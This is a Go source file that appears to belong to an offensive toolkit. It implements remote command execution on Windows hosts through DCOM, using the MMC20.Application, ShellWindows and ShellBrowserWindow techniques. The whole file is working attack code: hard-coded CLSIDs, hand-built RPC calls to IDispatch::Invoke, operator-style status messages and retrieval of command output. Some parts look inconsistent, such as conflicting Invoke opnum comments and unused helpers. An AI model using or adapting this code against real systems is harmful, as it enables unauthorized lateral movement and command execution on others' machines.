package exec

import (
	"fmt"
	"math/rand"
	"net"
	"time"
)

// DCOM CLSIDs and IIDs for the three supported variants.
var (
	// MMC20.Application CLSID: 49B2791A-B1AE-4C90-9B8E-E860BA07F889
	clsidMMC20 = [16]byte{
		0x1a, 0x79, 0xb2, 0x49, 0xae, 0xb1, 0x90, 0x4c,
		0x9b, 0x8e, 0xe8, 0x60, 0xba, 0x07, 0xf8, 0x89,
	}

	// ShellWindows CLSID: 9BA05972-F6A8-11CF-A442-00A0C90A8F39
	clsidShellWindows = [16]byte{
		0x72, 0x59, 0xa0, 0x9b, 0xa8, 0xf6, 0xcf, 0x11,
		0xa4, 0x42, 0x00, 0xa0, 0xc9, 0x0a, 0x8f, 0x39,
	}

	// ShellBrowserWindow CLSID: C08AFD90-F2A1-11D1-8455-00A0C91F3880
	clsidShellBrowserWindow = [16]byte{
		0x90, 0xfd, 0x8a, 0xc0, 0xa1, 0xf2, 0xd1, 0x11,
		0x84, 0x55, 0x00, 0xa0, 0xc9, 0x1f, 0x38, 0x80,
	}

	// IDispatch IID: 00020400-0000-0000-C000-000000000046
	iidIDispatch = [16]byte{
		0x00, 0x04, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
		0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
	}
)

// runDCOMExec executes a command using a DCOM interface on the target.
//
// Supported variants:
//   mmc20       - MMC20.Application Document.ActiveView.ExecuteShellCommand
//   shellwindows - ShellWindows (IShellFolderViewDual2) ShellExecute
//   shellbrowser - ShellBrowserWindow (same interface via root folder)
//
// All variants use DCOM over port 135 + dynamic for remote activation.
func runDCOMExec(command string, cfg *ExecConfig) (*ExecResult, error) {
	var (
		clsid [16]byte
		name  string
	)
	switch cfg.DCOMVariant {
	case DCOMVariantMMC20:
		clsid = clsidMMC20
		name = "MMC20.Application"
	case DCOMVariantShellWindows:
		clsid = clsidShellWindows
		name = "ShellWindows"
	case DCOMVariantShellBrowser:
		clsid = clsidShellBrowserWindow
		name = "ShellBrowserWindow"
	default:
		clsid = clsidMMC20
		name = "MMC20.Application"
	}

	fmt.Printf("[*] DCOMExec: activating %s on %s\n", name, cfg.Target)

	// Resolve the DCOM endpoint
	dynPort, err := resolveWMIEndpoint(cfg) // reuse OXID resolver
	if err != nil {
		dynPort = 135 // fall back to direct 135
	}

	objRef, err := dcomRemoteActivate(cfg, clsid, dynPort)
	if err != nil {
		return nil, fmt.Errorf("DCOM activate %s: %w", name, err)
	}

	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", cfg.Target, objRef.port), cfg.Timeout)
	if err != nil {
		return nil, fmt.Errorf("connect DCOM port %d: %w", objRef.port, err)
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(cfg.Timeout))

	sess := &dcomSession{conn: conn, cfg: cfg}

	var execErr error
	switch cfg.DCOMVariant {
	case DCOMVariantMMC20:
		execErr = dcomMMC20Execute(sess, objRef, command)
	case DCOMVariantShellWindows, DCOMVariantShellBrowser:
		execErr = dcomShellExecute(sess, objRef, command)
	default:
		execErr = dcomMMC20Execute(sess, objRef, command)
	}
	if execErr != nil {
		return nil, execErr
	}

	fmt.Printf("[+] DCOMExec: command dispatched via %s on %s\n", name, cfg.Target)

	var output string
	if cfg.ReadOutput && cfg.OutputFile != "" {
		time.Sleep(3 * time.Second)
		output, _ = readOutputFile(cfg, cfg.OutputFile)
	}

	return &ExecResult{Method: MethodDCOMExec, Target: cfg.Target, Command: command, Output: output}, nil
}

func dcomRemoteActivate(cfg *ExecConfig, clsid [16]byte, port int) (*dcomObjRef, error) {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", cfg.Target, port), cfg.Timeout)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(cfg.Timeout))

	sess := &dcomSession{conn: conn, cfg: cfg}
	if err := sess.dcomBindNoIPID(remoteActivationUUID); err != nil {
		return nil, fmt.Errorf("bind IRemoteActivation: %w", err)
	}
	return sess.remoteCreateInstance(clsid)
}

// dcomMMC20Execute calls Document.ActiveView.ExecuteShellCommand via IDispatch.
// opnum 8 on IDispatch is Invoke; we call it with the method ID for ExecuteShellCommand.
func dcomMMC20Execute(sess *dcomSession, obj *dcomObjRef, command string) error {
	if err := sess.dcomBind(iidIDispatch, obj.ipid); err != nil {
		return fmt.Errorf("bind IDispatch: %w", err)
	}

	// GetIDsOfNames("ExecuteShellCommand") then Invoke
	// Simplified: use the known DISPID for MMC20 ExecuteShellCommand = 0x0000000D
	// This is the method on MMC20.Application.Document.ActiveView
	exe, args := splitCommand(command)
	param := ""
	if len(args) > 0 {
		param = args[0]
	}
	err := sess.dispatchInvoke(0x0000000D, []string{
		exe,   // Command
		"",    // Directory
		param, // Parameters
		"1",   // WindowState (SW_SHOWNORMAL=1)
	})
	return err
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// dcomShellExecute calls ShellExecute via IShellFolderViewDual2::Application.ShellExecute.
func dcomShellExecute(sess *dcomSession, obj *dcomObjRef, command string) error {
	if err := sess.dcomBind(iidIDispatch, obj.ipid); err != nil {
		return fmt.Errorf("bind IDispatch: %w", err)
	}
	exe, args := splitCommand(command)
	argsStr := ""
	if len(args) > 0 {
		for _, a := range args {
			argsStr += a + " "
		}
	}
	// DISPID for ShellExecute on IShellFolderViewDual2 = 0x60020012
	return sess.dispatchInvoke(0x60020012, []string{
		exe,    // File
		argsStr, // vArgs
		"",      // vDir
		"open",  // vOperation
		"1",     // vShow
	})
}

// dispatchInvoke calls IDispatch::Invoke (opnum 6) with string arguments.
func (d *dcomSession) dispatchInvoke(dispID uint32, args []string) error {
	d.callID++
	var stub []byte

	// ORPCThis
	stub = le32(stub, 5)
	stub = le16(stub, 6)
	stub = le32(stub, 0)
	stub = le32(stub, 0)
	stub = append(stub, make([]byte, 8)...)

	// dispIdMember
	stub = le32(stub, dispID)

	// riid (IID_NULL)
	stub = append(stub, make([]byte, 16)...)

	// lcid
	stub = le32(stub, 0x0409) // en-US

	// wFlags = DISPATCH_METHOD (1)
	stub = le32(stub, 1)

	// pDispParams: DISPPARAMS with string VARIANTs
	stub = le32(stub, uint32(len(args))) // cArgs
	stub = le32(stub, 0)                 // cNamedArgs

	for _, arg := range args {
		argU := utf16LE(arg)
		stub = le16(stub, 0x0008) // VT_BSTR
		stub = le16(stub, 0)
		stub = le32(stub, 0)
		stub = le32(stub, uint32(len(argU)))
		stub = append(stub, argU...)
	}

	// pExcepInfo (NULL) + puArgErr (NULL)
	stub = le32(stub, 0)
	stub = le32(stub, 0)
	stub = le32(stub, 0)

	_, err := d.callRPCRaw(6, stub)
	return err
}

// randDCOMPort returns a random port in the Windows dynamic range for DCOM.
func randDCOMPort() int {
	return 49152 + rand.Intn(16383)
}
